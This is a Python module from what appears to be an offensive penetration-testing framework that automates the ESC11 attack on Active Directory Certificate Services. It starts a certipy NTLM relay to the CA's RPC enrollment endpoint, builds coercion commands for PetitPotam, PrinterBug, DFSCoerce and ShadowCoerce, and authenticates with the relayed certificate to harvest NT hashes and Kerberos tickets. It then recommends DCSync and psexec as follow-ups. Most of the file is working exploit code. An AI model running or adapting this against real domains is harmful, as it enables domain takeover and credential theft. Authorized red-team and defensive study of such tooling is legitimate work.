"""
winxploit.modules.ad.adcs.esc11 - ESC11: NTLM Relay to RPC Enrollment
=======================================================================

Exploits **ESC11** -- NTLM relay to the AD CS RPC certificate enrollment
interface (ICertPassage Remote Protocol / MS-ICPR).  This is similar to
ESC8 but targets the RPC endpoint instead of HTTP web enrollment.

**Vulnerability conditions**:

1. The CA exposes the ICertPassage RPC interface.
2. The ``IF_ENFORCEENCRYPTICERTREQUEST`` flag is **not** set on the CA
   (i.e., the CA does not enforce encryption for RPC requests).
3. The attacker can coerce NTLM authentication from a target machine.

**Attack flow**:

1. Start an NTLM relay server targeting the CA's RPC enrollment endpoint
   (``ncacn_ip_tcp:CA_HOST[cert]``).
2. Coerce NTLM authentication from the target (PetitPotam, etc.).
3. The relay server forwards the auth and requests a certificate.
4. Authenticate with the obtained certificate.

**OPSEC Considerations**:

- NTLM relay and coercion generate significant network artifacts.
- Certificate enrollment event on the CA.
- OPSEC rating: HIGH (active network attack).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)


class ESC11Module(BaseModule):
    """Exploit ESC11: relay NTLM authentication to the AD CS ICPR RPC
    endpoint to obtain certificates.

    Typical usage::

        use ad/adcs/esc11
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set CA_HOST ca.corp.local
        set COERCE_TARGET dc01.corp.local
        set LISTENER_IP 10.0.0.50
        run
    """

    name = "ad/adcs/esc11"
    description = (
        "ESC11 -- NTLM relay to AD CS ICPR RPC endpoint for "
        "certificate enrollment without encryption enforcement"
    )
    authors = [
        "Bing0o (original ESC11 research)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
        "https://attack.mitre.org/techniques/T1557/001/",
    ]
    mitre_attack = ["T1649", "T1557.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "NTLM relay network traffic",
        "RPC connections to CA ICPR endpoint",
        "Coercion RPC calls",
        "Certificate enrollment event (Event ID 4887)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username (for coercion trigger)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="CA_HOST",
            description="CA server hostname or IP (RPC endpoint)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="COERCE_TARGET",
            description="Target host to coerce NTLM auth from",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_IP",
            description="IP for the NTLM relay listener",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="COERCE_METHOD",
            description="Authentication coercion method",
            option_type=OptionType.ENUM,
            required=True,
            default="PETITPOTAM",
            choices=["PETITPOTAM", "PRINTERBUG", "DFSCOERCE", "SHADOWCOERCE"],
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template for the relay request",
            option_type=OptionType.STRING,
            required=True,
            default="DomainController",
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the CA's ICPR RPC endpoint is accessible without encryption."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
            )

            ca_name = self.get_option("CA_NAME")
            for ca in find_result.cas:
                if ca.ca_name.lower() == ca_name.lower():
                    if any("ESC11" in v.upper() for v in ca.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"CA '{ca_name}' does not enforce encryption "
                                f"for ICPR requests (ESC11)"
                            ),
                        )
                    # Check enforce encryption flag
                    if ca.enforce_encryption_for_requests and (
                        ca.enforce_encryption_for_requests.lower()
                        in ("disabled", "false", "no")
                    ):
                        return CheckResult.likely_vulnerable(
                            confidence=0.85,
                            details=(
                                f"CA '{ca_name}' has encryption enforcement "
                                f"disabled: {ca.enforce_encryption_for_requests}"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details="CA appears to enforce encryption for ICPR requests",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ESC11 NTLM relay to RPC enrollment."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        ca_host = self.get_option("CA_HOST")
        coerce_target = self.get_option("COERCE_TARGET")
        listener_ip = self.get_option("LISTENER_IP")
        coerce_method = self.get_option("COERCE_METHOD")
        template_name = self.get_option("TEMPLATE_NAME")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        output_lines.append("=" * 72)
        output_lines.append("  ESC11 -- NTLM Relay to ICPR RPC Enrollment")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:      {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:         {domain}")
        output_lines.append(f"  CA:             {ca_name}")
        output_lines.append(f"  CA host:        {ca_host}")
        output_lines.append(f"  Coerce target:  {coerce_target}")
        output_lines.append(f"  Coerce method:  {coerce_method}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # Step 1: Start NTLM relay targeting RPC
            output_lines.append("[*] Step 1: Starting NTLM relay to ICPR RPC ...")
            output_lines.append(
                f"[*]   RPC target: ncacn_ip_tcp:{ca_host}[cert]"
            )

            # Build relay command targeting RPC instead of HTTP
            s_ca_name = sanitize_command_arg(ca_name)
            s_template_name = sanitize_command_arg(template_name)
            s_ca_host = sanitize_command_arg(ca_host)
            relay_cmd = (
                f"certipy relay -ca {s_ca_name} "
                f"-template {s_template_name} "
                f"-target 'rpc://{s_ca_host}'"
            )
            result = await session.execute(relay_cmd)
            relay_stdout = result.stdout if hasattr(result, "stdout") else str(result)
            if not relay_stdout:
                logger.debug("Relay server produced no stdout output")
            output_lines.append("[*]   Relay server started")
            output_lines.append("")

            # Step 2: Trigger coercion
            output_lines.append(f"[*] Step 2: Triggering {coerce_method} ...")
            coerce_ok = await self._trigger_coercion(
                session, coerce_method, coerce_target, listener_ip,
                domain, username, password, ntlm_hash,
            )
            output_lines.append(
                f"[{'+'if coerce_ok else '-'}] Coercion: "
                f"{'triggered' if coerce_ok else 'failed'}"
            )
            output_lines.append("")

            # Step 3: Check for certificate
            output_lines.append("[*] Step 3: Checking for relayed certificate ...")
            pfx_pattern = f"{coerce_target.split('.')[0]}.pfx"

            auth_result = await wrapper.auth(
                session,
                pfx=pfx_pattern,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success:
                output_lines.append("[+] RPC relay successful!")
                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or coerce_target,
                        value=auth_result.nt_hash,
                        source=f"ESC11 ICPR relay via {coerce_method}",
                    ))
                if auth_result.ccache_path:
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description="TGT from ESC11 relay",
                    ))
            else:
                output_lines.append("[-] Relay/authentication did not complete")

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC11 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Coerce method:  {coerce_method}")
            output_lines.append(
                f"  Relay success:  {'Yes' if auth_result.success else 'No'}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC11 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC11",
                "ca_name": ca_name,
                "coerce_target": coerce_target,
                "coerce_method": coerce_method,
                "relay_success": auth_result.success,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649", "T1557.001"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    async def _trigger_coercion(
        self,
        session: Any,
        method: str,
        target: str,
        listener: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> bool:
        """Trigger NTLM authentication coercion from the target."""
        # Sanitize all user-controlled inputs to prevent command injection
        s_target = sanitize_command_arg(target)
        s_listener = sanitize_command_arg(listener)
        s_domain = sanitize_command_arg(domain)
        s_username = sanitize_command_arg(username)
        s_password = sanitize_command_arg(password or "")

        if method == "PETITPOTAM":
            cmd = (
                f"python3 -m petitpotam {s_listener} {s_target} "
                f"-u {s_username} -p '{s_password}' -d {s_domain}"
            )
        elif method == "PRINTERBUG":
            cmd = (
                f"python3 -m printerbug {s_domain}/{s_username}:"
                f"'{s_password}'@{s_target} {s_listener}"
            )
        elif method == "DFSCOERCE":
            cmd = (
                f"python3 -m dfscoerce -u {s_username} -p '{s_password}' "
                f"-d {s_domain} {s_listener} {s_target}"
            )
        elif method == "SHADOWCOERCE":
            cmd = (
                f"python3 -m shadowcoerce -u {s_username} -p '{s_password}' "
                f"-d {s_domain} {s_listener} {s_target}"
            )
        else:
            return False

        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            rc = getattr(result, "return_code", -1)
            return rc == 0 or "success" in stdout.lower()
        except Exception as exc:
            logger.error("Coercion (%s) failed: %s", method, exc)
            return False

    def _build_wrapper(self) -> CertipyWrapper:
        return CertipyWrapper(
            target=self.get_option("RHOST"),
            domain=self.get_option("DOMAIN"),
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD"),
            ntlm_hash=self.get_option("NTLM_HASH"),
        )
